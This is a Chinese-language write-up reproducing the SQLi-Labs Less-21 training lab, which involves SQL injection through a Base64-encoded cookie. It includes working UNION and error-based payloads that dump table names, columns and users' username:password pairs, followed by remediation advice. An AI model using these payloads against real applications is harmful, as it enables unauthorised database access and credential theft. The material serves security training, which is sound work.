# 漏洞复现报告：SQLi-Labs Less-21 – Cookie Base64 编码注入

## 1. 漏洞概述

- **漏洞类型**：SQL 注入 – Cookie 经 Base64 编码后的单引号闭合注入
- **风险等级**：高危（编码混淆常绕过初级 WAF）
- **影响范围**：对 Cookie 做 `base64_encode` 后直接拼 SQL 的应用

## 2. 环境说明

- **靶机**：Docker + `acgpiano/sqli-labs`
- **攻击机**：本机 + Burp Suite + Base64 编解码（或 Python 一行命令）
- **前置条件**：`admin/admin` 登录，观察 Cookie 形如 `uname=YWRtaW4%3D`（`admin` 的 Base64，URL 编码后 `=` 变 `%3D`）

## 3. 漏洞原理分析

后端逻辑：

```
cookee = base64_decode(_COOKIE['uname']);
sql = "SELECT * FROM users WHERE username=('cookee') LIMIT 0,1";
```

注意闭合是 `('...')`——**单引号 + 圆括号**。因为先 `base64_decode` 再拼接，所以明文 payload 必须先 Base64 编码再放进 Cookie，否则解码后是乱码。

识别技巧：Cookie 值以 `=` 或 `%3D` 结尾、字符集符合 `[A-Za-z0-9+/=]` → 高度怀疑 Base64。

## 4. 复现步骤

### 4.1 确认编码与闭合

原始 Cookie：`uname=YWRtaW4%3D` → 解码 `admin`。
测试闭合（明文先构造，再编码）：

```
明文： admin') #
Base64： YWRtaW4nKSAgIw==
URL 编码后： YWRtaW4nKSAgIw%3D%3D
```

把 Cookie 改为 `uname=YWRtaW4nKSAgIw%3D%3D`，若报错 → 闭合 `')` 确认。

### 4.2 编码辅助命令

```
编码
echo -n "admin') #" | base64
解码
echo -n "YWRtaW4nKSAgIw==" | base64 -d
```

或 Python：

```
import base64
print(base64.b64encode(b"admin') UNION SELECT 1,2,database()#").decode())
```

### 4.3 UNION 爆库

明文 payload：

```
admin') UNION SELECT 1,2,DATABASE()#
```

Base64 后写入 Cookie，页面回显数据库名。

### 4.4 爆表 / 列 / 数据

明文依次：

```
admin') UNION SELECT 1,2,GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=DATABASE()#

admin') UNION SELECT 1,2,GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users'#

admin') UNION SELECT 1,2,GROUP_CONCAT(username,0x3a,password) FROM users#
```

每次都 Base64 编码后替换 Cookie 值（记得把 `=` 换成 `%3D` 或让 Burp 自动 URL 编码）。

### 4.5 报错注入备用

明文：

```
admin') AND EXTRACTVALUE(1, CONCAT(0x7e,(SELECT GROUP_CONCAT(username,0x3a,password) FROM (SELECT * FROM users) x),0x7e))#
```

编码后放入 Cookie。

### 4.6 验证原理

Base64 只是**传输层编码**，不是防御。服务端 `base64_decode` 之后拿到的就是原始攻击字符串，闭合 `')` 照样生效。这类"编码伪防护"在真实业务里很常见（还有 Hex、URL、JSON 嵌套等变体）。

## 5. 风险分析

- 编码让 payload 在 URL/日志里看起来"无害"，**初级 WAF 规则容易漏检**
- 攻击者可自由构造任意明文字段再编码，绕过黑名单过滤
- 若 Cookie 未签名，还可配合越权

## 6. 修复建议

- 编码 ≠ 防御，解码后必须走 `PreparedStatement`
- Cookie 内容改为**服务端签名的 Session ID**，不把用户名放 Cookie
- WAF 增加"解码后再检测"能力（Base64/Hex/URL 多层解码归一化）
- 设置 `HttpOnly` + `Secure` Cookie

## 7. 排错记录

| 现象 | 原因 | 解决 |
|------|------|------|
| 编码后仍报错乱码 | 没做 URL 编码，`=` 被截断 | 把 `=` 替换为 `%3D` |
| 闭合不对一直报错 | 实际是 `')` 不是 `'` | 用 `admin') #` 测试 |
| UNION 无回显 | 列数不是 3 | `ORDER BY` 重新探测 |
| 解码出来是乱码 | 编码时带了换行 | `echo -n` 去掉尾部换行 |

## 8. 参考资料

- SQLi-Labs 源码 `Less-21/index.php`
- [RFC 4648 Base64 规范](https://datatracker.ietf.org/doc/html/rfc4648)
- [PortSwigger: SQL injection in cookies](https://portswigger.net/web-security/sql-injection)